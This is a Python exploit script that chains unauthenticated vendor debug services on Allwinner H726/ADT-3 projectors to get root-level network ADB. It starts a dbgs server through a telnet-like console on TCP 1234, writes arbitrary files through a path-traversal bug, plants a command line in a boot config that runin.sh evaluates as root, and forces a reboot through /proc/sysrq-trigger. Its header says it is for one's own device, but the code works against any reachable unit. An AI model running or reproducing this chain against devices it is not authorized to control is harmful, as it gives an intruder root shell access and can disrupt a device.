#!/usr/bin/env python3
"""
Deterministic network-ADB enabler for Allwinner H726 / ADT-3 projectors that run
the CF-Vision display debug console on TCP 1234.

Chain (tested on Android 14, userdebug, ro.adb.secure=0, armeabi-v7a):
  TCP 1234 (CF-Vision console) -> `dbgs start` -> dbgs server on TCP 65529
  -> dbgs file write (path traversal) -> /sdcard/runin_config
  -> sysrq reboot -> /system/bin/runin.sh evaluates `loop=...` as root on boot
  -> adbd listens on TCP 5555 -> `adb connect IP:5555` becomes `device`.

Use only on your own device. This relies on unauthenticated vendor debug
services exposed on the local network.
"""

from __future__ import annotations

import argparse
import shutil
import socket
import struct
import subprocess
import sys
import time

CONSOLE_PORT = 1234
DBGS_PORT = 65529
ADB_PORT = 5555

# dbgs server protocol (lib_dp_dbgs.so, vendor/vs/display_driver_1/dbgsvr):
# request  = <cmd:u16 LE><len:u16 LE><payload>
# response = <len:u16 LE><payload>
CMD_PING = 0x01
CMD_OPEN = 0x18
CMD_READ = 0x24
CMD_WRITE = 0x25

# OPEN flag bytes. The vendor helper maps them to Linux open(2) flags:
#   (1, 0) -> O_RDONLY
#   (0, 1) -> O_WRONLY
#   (1, 1) -> O_RDWR | O_CREAT | O_TRUNC
OPEN_RDONLY = (1, 0)
OPEN_WRONLY = (0, 1)
OPEN_WRITE_TRUNC = (1, 1)

RUNIN_CONFIG = "/sdcard/runin_config"
RUNIN_COMMAND = (
    "loop=1;"
    "settings put global adb_enabled 1;"
    "settings put global development_settings_enabled 1;"
    "setprop persist.sys.usb.config adb;"
    "setprop service.adb.tcp.port 5555;"
    "setprop persist.adb.tcp.port 5555;"
    "setprop ctl.start adbd;"
    "sleep 2;"
    "setprop ctl.restart adbd"
)


def log(msg: str) -> None:
    print(f"[*] {msg}", flush=True)


def ok(msg: str) -> None:
    print(f"[+] {msg}", flush=True)


def warn(msg: str) -> None:
    print(f"[!] {msg}", flush=True)


def fail(msg: str) -> None:
    print(f"[-] {msg}", file=sys.stderr, flush=True)


def tcp_open(host: str, port: int, timeout: float = 0.7) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


def recv_exact(sock: socket.socket, size: int) -> bytes:
    data = b""
    while len(data) < size:
        chunk = sock.recv(size - len(data))
        if not chunk:
            raise ConnectionError("connection closed before response was complete")
        data += chunk
    return data


def dbgs_request(host: str, cmd: int, payload: bytes = b"", timeout: float = 4.0) -> bytes:
    sock = socket.create_connection((host, DBGS_PORT), timeout=2.0)
    try:
        sock.settimeout(timeout)
        sock.sendall(struct.pack("<HH", cmd, len(payload)) + payload)
        header = recv_exact(sock, 2)
        length = struct.unpack("<H", header)[0]
        return recv_exact(sock, length)
    finally:
        try:
            sock.close()
        except OSError:
            pass


def dbgs_ping(host: str) -> bool:
    try:
        data = dbgs_request(host, CMD_PING, b"", timeout=2.0)
    except (OSError, ConnectionError):
        return False
    return len(data) == 2 and struct.unpack("<H", data)[0] in (2, 3)


def console_start_dbgs(host: str, attempts: int = 12) -> bool:
    """Send `dbgs start` to the CF-Vision console on TCP 1234.

    The console speaks a lightweight telnet-ish protocol and is timing
    sensitive: answer with DO SGA early, then send the command line at ~0.55s.
    The service can also drop connections intermittently, so retry.
    """
    for attempt in range(1, attempts + 1):
        log(f"console 1234: sending `dbgs start` (attempt {attempt}/{attempts})")
        try:
            sock = socket.create_connection((host, CONSOLE_PORT), timeout=2.0)
        except OSError as exc:
            log(f"console connect failed: {exc}")
            time.sleep(0.4)
            continue

        sock.settimeout(0.04)
        start = time.time()
        sent_iac = False
        sent_cmd = False
        try:
            while time.time() - start < 1.6:
                try:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                except socket.timeout:
                    pass
                except OSError:
                    break

                elapsed = time.time() - start
                if not sent_iac and elapsed >= 0.05:
                    try:
                        sock.sendall(b"\xff\xfd\x03")  # IAC DO SUPPRESS-GO-AHEAD
                    except OSError:
                        break
                    sent_iac = True
                if not sent_cmd and elapsed >= 0.55:
                    try:
                        sock.sendall(b"dbgs start\r\n")
                    except OSError:
                        break
                    sent_cmd = True
        finally:
            try:
                sock.close()
            except OSError:
                pass

        deadline = time.time() + 2.2
        while time.time() < deadline:
            if dbgs_ping(host):
                ok(f"dbgs server is listening on {host}:{DBGS_PORT}")
                return True
            time.sleep(0.15)
        time.sleep(0.3)

    return False


def ensure_dbgs(host: str) -> bool:
    if dbgs_ping(host):
        ok(f"dbgs server already listening on {host}:{DBGS_PORT}")
        return True
    if not tcp_open(host, CONSOLE_PORT):
        fail(f"TCP {CONSOLE_PORT} is closed on {host} (unsupported firmware or wrong IP)")
        return False
    if not console_start_dbgs(host):
        fail("could not start the dbgs server")
        return False
    return True


def dbgs_open(host: str, absolute_path: str, flags: tuple[int, int]) -> int:
    # The vendor OPEN handler prefixes /Reserve0/mips/ (or /tmp/ after mounting
    # mmcblk0p4) and does not filter `..`, so ../.. escapes to the filesystem root.
    relative = "../../" + absolute_path.lstrip("/")
    payload = bytes(flags) + relative.encode("utf-8") + b"\x00"
    data = dbgs_request(host, CMD_OPEN, payload, timeout=8.0)
    if len(data) < 4:
        raise RuntimeError(f"short OPEN response for {absolute_path}")
    fd = struct.unpack("<i", data[:4])[0]
    if fd < 0:
        raise RuntimeError(f"OPEN failed for {absolute_path} (fd={fd})")
    return fd


def dbgs_read_fd(host: str, fd: int, max_bytes: int = 8192) -> bytes:
    request_len = min(max_bytes, 8192)
    data = dbgs_request(host, CMD_READ, struct.pack("<II", fd, request_len), timeout=4.0)
    if len(data) < 4:
        raise RuntimeError("short READ response")
    read_len = struct.unpack("<i", data[:4])[0]
    if read_len <= 0:
        return b""
    return data[4:4 + read_len]


def dbgs_write_fd(host: str, fd: int, data: bytes) -> int:
    written = 0
    # Handler payload is capped at 16 KiB; the 8-byte header leaves 0x3FF8.
    for offset in range(0, len(data), 4096):
        chunk = data[offset:offset + 4096]
        resp = dbgs_request(
            host,
            CMD_WRITE,
            struct.pack("<II", fd, len(chunk)) + chunk,
            timeout=5.0,
        )
        if len(resp) < 4:
            raise RuntimeError("short WRITE response")
        count = struct.unpack("<i", resp[:4])[0]
        if count <= 0:
            raise RuntimeError(f"WRITE failed at offset {offset} (ret={count})")
        written += count
        if count < len(chunk):
            remaining = chunk[count:]
            while remaining:
                resp = dbgs_request(
                    host,
                    CMD_WRITE,
                    struct.pack("<II", fd, len(remaining)) + remaining,
                    timeout=5.0,
                )
                if len(resp) < 4:
                    raise RuntimeError("short WRITE response")
                n = struct.unpack("<i", resp[:4])[0]
                if n <= 0:
                    raise RuntimeError(f"WRITE failed while flushing (ret={n})")
                written += n
                remaining = remaining[n:]
    return written


def dbgs_read_file(host: str, absolute_path: str, max_bytes: int = 32768) -> bytes:
    fd = dbgs_open(host, absolute_path, OPEN_RDONLY)
    out = b""
    while len(out) < max_bytes:
        chunk = dbgs_read_fd(host, fd, min(8192, max_bytes - len(out)))
        if not chunk:
            break
        out += chunk
    return out


def verify_target(host: str) -> None:
    """Refuse to continue unless the expected boot hook is present."""
    log("checking target firmware hook (runin.sh / runin.rc)...")
    try:
        runin_sh = dbgs_read_file(host, "/system/bin/runin.sh", 16384)
        runin_rc = dbgs_read_file(host, "/system/etc/init/runin.rc", 4096)
    except (OSError, RuntimeError, ConnectionError) as exc:
        raise RuntimeError(f"cannot read target files through dbgs: {exc}") from exc

    if b"/sdcard/runin_config" not in runin_sh or b"eval $line" not in runin_sh:
        raise RuntimeError(
            "unsupported firmware: /system/bin/runin.sh does not match the expected root-eval hook"
        )
    if b"/system/bin/runin.sh" not in runin_rc or b"sys.boot_completed=1" not in runin_rc:
        raise RuntimeError(
            "unsupported firmware: /system/etc/init/runin.rc does not start runin.sh at boot completion"
        )
    ok("target firmware has the expected runin.sh root-eval hook")


def write_runin_config(host: str) -> None:
    content = (RUNIN_COMMAND + "\n").encode("utf-8")
    log(f"writing {RUNIN_CONFIG} via dbgs path traversal...")
    fd = dbgs_open(host, RUNIN_CONFIG, OPEN_WRITE_TRUNC)
    written = dbgs_write_fd(host, fd, content)
    if written != len(content):
        raise RuntimeError(f"short write to {RUNIN_CONFIG}: {written}/{len(content)}")

    readback = dbgs_read_file(host, RUNIN_CONFIG, 4096)
    if readback.strip() != content.strip():
        raise RuntimeError(f"verification failed for {RUNIN_CONFIG}: {readback!r}")
    ok(f"{RUNIN_CONFIG} written and verified ({len(content)} bytes)")


def reboot_via_sysrq(host: str) -> None:
    log("enabling kernel sysrq via dbgs...")
    fd = dbgs_open(host, "/proc/sys/kernel/sysrq", OPEN_WRONLY)
    dbgs_write_fd(host, fd, b"1")

    value = dbgs_read_file(host, "/proc/sys/kernel/sysrq", 16)
    if not value.strip().startswith(b"1"):
        raise RuntimeError(f"sysrq did not become enabled (value={value!r})")

    log("triggering reboot via /proc/sysrq-trigger...")
    fd = dbgs_open(host, "/proc/sysrq-trigger", OPEN_WRONLY)
    try:
        dbgs_write_fd(host, fd, b"s")  # emergency sync
        time.sleep(1.0)
        dbgs_write_fd(host, fd, b"b")  # reboot
    except (OSError, ConnectionError):
        # Expected: the projector reboots before it can answer the request.
        pass
    ok("reboot triggered")


def adb_cmd(args: list[str], timeout: float = 8.0) -> tuple[int, str]:
    try:
        proc = subprocess.run(
            ["adb", *args],
            capture_output=True,
            text=True,
            timeout=timeout,
        )
    except FileNotFoundError:
        return 127, "adb: command not found"
    except subprocess.TimeoutExpired:
        return 124, "adb: timeout"
    return proc.returncode, (proc.stdout or "") + (proc.stderr or "")


def adb_device_ready(host: str) -> bool:
    serial = f"{host}:{ADB_PORT}"
    adb_cmd(["connect", serial], timeout=8.0)
    rc, out = adb_cmd(["-s", serial, "get-state"], timeout=6.0)
    return rc == 0 and out.strip() == "device"


def wait_for_adb(host: str, timeout: int) -> bool:
    serial = f"{host}:{ADB_PORT}"
    log(f"waiting for projector reboot and ADB at {serial} (timeout {timeout}s)...")
    deadline = time.time() + timeout
    last_report = 0.0
    while time.time() < deadline:
        adb_cmd(["connect", serial], timeout=8.0)
        rc, out = adb_cmd(["-s", serial, "get-state"], timeout=6.0)
        if rc == 0 and out.strip() == "device":
            ok(f"ADB connected: {serial} -> device")
            return True
        now = time.time()
        if now - last_report >= 10:
            log("still waiting for boot / runin.sh to bring adbd up...")
            last_report = now
        time.sleep(2.0)
    return False


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Deterministically enable network ADB on an Allwinner H726/ADT-3 projector "
                    "with the CF-Vision debug console (TCP 1234).",
    )
    parser.add_argument("ip", help="projector IP address on your local network")
    parser.add_argument("--timeout", type=int, default=180,
                        help="seconds to wait for ADB after reboot (default: 180)")
    parser.add_argument("--no-reboot", action="store_true",
                        help="only start dbgs and write/verify runin_config; do not reboot")
    parser.add_argument("--force", action="store_true",
                        help="run the chain even if ADB already appears connected")
    args = parser.parse_args()

    if not shutil.which("adb"):
        fail("`adb` was not found in PATH. Install Android platform-tools first.")
        return 2

    if not args.force and not args.no_reboot and adb_device_ready(args.ip):
        ok(f"ADB is already connected on {args.ip}:{ADB_PORT}")
        return 0

    log(f"target: {args.ip}")
    if not tcp_open(args.ip, CONSOLE_PORT) and not dbgs_ping(args.ip):
        fail(f"neither TCP {CONSOLE_PORT} (CF-Vision console) nor TCP {DBGS_PORT} (dbgs) is reachable. "
             "Wrong IP, different network, or unsupported firmware.")
        return 2

    if not ensure_dbgs(args.ip):
        return 1

    try:
        verify_target(args.ip)
        write_runin_config(args.ip)
    except (OSError, RuntimeError, ConnectionError) as exc:
        fail(str(exc))
        return 1

    if args.no_reboot:
        ok("done (no reboot requested). Run again without --no-reboot to finish.")
        return 0

    try:
        reboot_via_sysrq(args.ip)
    except (OSError, RuntimeError, ConnectionError) as exc:
        fail(f"reboot failed: {exc}")
        return 1

    if not wait_for_adb(args.ip, args.timeout):
        fail(f"ADB did not come up within {args.timeout}s. "
             "The projector may still be booting; try: adb connect "
             f"{args.ip}:{ADB_PORT}")
        return 1

    ok("Done. Network ADB is enabled.")
    print(f"     adb -s {args.ip}:{ADB_PORT} shell")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
